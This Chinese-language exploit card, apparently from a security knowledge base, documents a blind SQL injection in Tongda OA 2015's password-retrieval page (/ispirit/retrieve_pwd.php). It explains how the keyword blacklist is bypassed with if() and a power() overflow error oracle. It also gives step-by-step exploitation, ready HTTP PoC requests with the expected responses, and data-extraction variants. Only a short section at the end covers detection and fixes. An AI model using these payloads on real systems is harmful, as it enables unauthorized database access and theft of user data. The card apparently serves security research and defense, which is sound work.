---
id: web-generic-sqli-tongda-oa-2015-retrieve-pwd-username-if-power-blind
title: 通达OA 2015 /ispirit/retrieve_pwd.php 用户名盲注：if()+power() 绕过 sql_injection 黑名单做布尔/报错判库
type: scenario
domain: web
path: web/generic/sqli
technique: tongda-oa-2015-retrieve-pwd-if-power-blind-sqli
aliases:
- 通达OA retrieve_pwd 注入
- _GET[username] 注入
- power(88888,88) 盲注
- sql_injection 黑名单绕过
tags:
- sqli
- tongda-oa
- php
- blind
- boolean
- blacklist-bypass
- oa
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V850
  verified_at: '2026-11-16T08:36:24+08:00'
  notes: 已对照原文与图20-27 核对：retrieve_pwd.php 直拼 BYNAME='{username}'、exequery→db_query 首行 sql_injection(,"'")、黑名单未含 if/length/database/substr/power、power(88888,88) 溢出报错做布尔 oracle、原测试 length=6 报错/5 正常与 database()='td_oa' 真假回显均与卡片一致；_GET[username] 请求形态与代码 $_GET['username'] 差异已注明。原目标 2015 环境版本，无受影响区间，未设 versions。dedup 与 2013/2017 卡 related 不同机制；dup-scan 无本卡 pair。
---

## 一句话结论

通达OA 2015 的 `/ispirit/retrieve_pwd.php` 把用户名直接拼进 `SELECT ... WHERE BYNAME='{$username}'`，下游 `db_query` 虽调用 `sql_injection($Q, "'")` 黑名单，但只拦 `union/sleep/benchmark/load_file/cast/ord/ascii/extractvalue/updatexml/into outfile/exp` 等关键字，不拦 `if()`、`length()`、`database()`、`substr()`、`power()`；用 `admin' or if(条件,1,power(88888,88)) and 'a'='a` 即可让条件为真时页面正常、为假时 `power` 溢出报错，形成稳定布尔/报错 oracle（原文判出库长 5、库名 `td_oa`）。

## 原理

- **注入点**：`retrieve_pwd.php` 取 `username` 直接拼成 `SELECT UID,USER_ID,USER_NAME,USEING_KEY FROM USER WHERE BYNAME='{$username}'`，再 `exequery(TD::conn(), $query)`；`exequery` → `db_query` 第一行 `sql_injection($Q, "'")` 做黑名单。
- **黑名单的盲区**：`sql_injection` 先把成对单引号内的内容替换为 `$s$`，再对剩余字符串 `strtolower` 后检查 `union`、`sleep`、`benchmark`、`load_file`、`cast`、`ord`、`ascii`、`extractvalue`、`updatexml`、`into outfile`、`exp` 等关键字。`if`、`length`、`database`、`substr`、`power` 不在名单中，因此可以构造布尔表达式。
- **报错 oracle**：`power(88888,88)` 在 MySQL 中超出 DOUBLE 范围会报错（`DOUBLE value is out of range`）；把它放在 `if(condition,1,power(...))` 的 false 分支，condition 为真时页面走正常流程（存在用户 → “没有设置默认邮箱”提示），为假时页面报错（原文为“错误，请联系管理员 文件: /ispirit/retrieve_pwd.php”）。
- **为什么能注入**：payload 先闭合 `BYNAME='` 的引号，再追加 `or if(...) and 'a'='a` 保持语法平衡；虽然单引号内容会被过滤为 `$s$`，但 `or if(...)` 位于引号外，黑名单又不认识这些函数，最终整句进入 `mysql_query` 执行。
- **参数形态**：原文请求使用 `?_GET[username]=...`（HackBar 中的写法），代码截图为 `$_GET["username"]`；不同版本参数取值方式可能有差异，按目标实际响应调整参数名，payload 形态不变。

## 触发条件

- 通达OA 2015（原文环境；该 `sql_injection` 黑名单在其它年份版本也可见）且 `/ispirit/retrieve_pwd.php` 可未授权访问。
- MySQL 的 `power()` 溢出会报错（默认 DOUBLE 运算即触发），且页面区分正常/报错两种响应。
- `username` 参数未被额外引号黑名单或参数化查询处理（原文版本满足）。

## 利用步骤

1. 发 `?_GET[username]=admin' or 1=1 and 'a'='a` 观察与普通用户名的响应差异，确认注入。
2. 用长度判断：`admin' or if((length(database())=5),1,power(88888,88)) and 'a'='a`；条件真返回正常页，假返回 SQL 错误页（原文测试 6 报错、5 正常）。
3. 用等值判断库名：`admin' or if((database()='td_oa'),1,power(888888,88))and'a'='a`；真正常、假报错。
4. 将 `database()` 换成 `substr((select ...),N,1)` 或 `ascii(substr(...))` 等逐字符提取数据；若 `ascii` 被拦，用 `hex()`/`conv()`/比较运算替代。
5. 也可用时间盲注替代，但 `sleep`/`benchmark` 在黑名单内，需要换其它延时/报错技巧。

## PoC

```http
GET /ispirit/retrieve_pwd.php?_GET[username]=admin' or if((length(database())=5),1,power(88888,88)) and 'a'='a HTTP/1.1
Host: target
```

```text
条件为真：您没有设置“电子邮件外发默认邮箱”，请联系管理员重置密码
条件为假：错误，请联系管理员  文件: /ispirit/retrieve_pwd.php
```

```http
GET /ispirit/retrieve_pwd.php?_GET[username]=admin' or if((database()='td_oa'),1,power(888888,88))and'a'='a HTTP/1.1
Host: target
```

## 变体与关联

- 同一过滤器的引号配对绕过（2017 keywords）见 [[web-generic-sqli-tongda-oa-2017-keywords-querystring-quote-pairing-bypass]]；2013 ugo.php 的报错注入（只拦 union/into）见 [[web-generic-sqli-tongda-oa-2013-ugo-oa-user-double-urlencode-error-injection]]。
- 变体：若 `power` 被拦，可用 `exp(710)`（但黑名单含 `exp`）、`GTID_SUBSET`、`updatexml`（黑名单含）之外的报错函数；若页面不显示错误，改用基于页面内容/长度的布尔盲注。
- 通用黑名单绕过思路可参考 [[web-generic-sqli-case-sensitive-blacklist-backslash-blind-ascii]]、[[web-generic-sqli-login-quote-escape-tab-substr-from-for-ascii-blind]]。

## 检测与防御

- **修复**：`retrieve_pwd.php` 的用户名查询改为预处理/参数化；`sql_injection` 黑名单不是安全边界，应移除并统一使用参数化查询。
- **检测**：监控 `retrieve_pwd` 请求中出现 `if(`、`power(`、`database()`、`substr(`、`information_schema` 等特征；对同一 IP 高频不同 username 请求与页面报错率突增告警。
- **加固**：找回密码接口加验证码、限速与统一错误文案（不区分用户存在/不存在），关闭详细 SQL 报错。
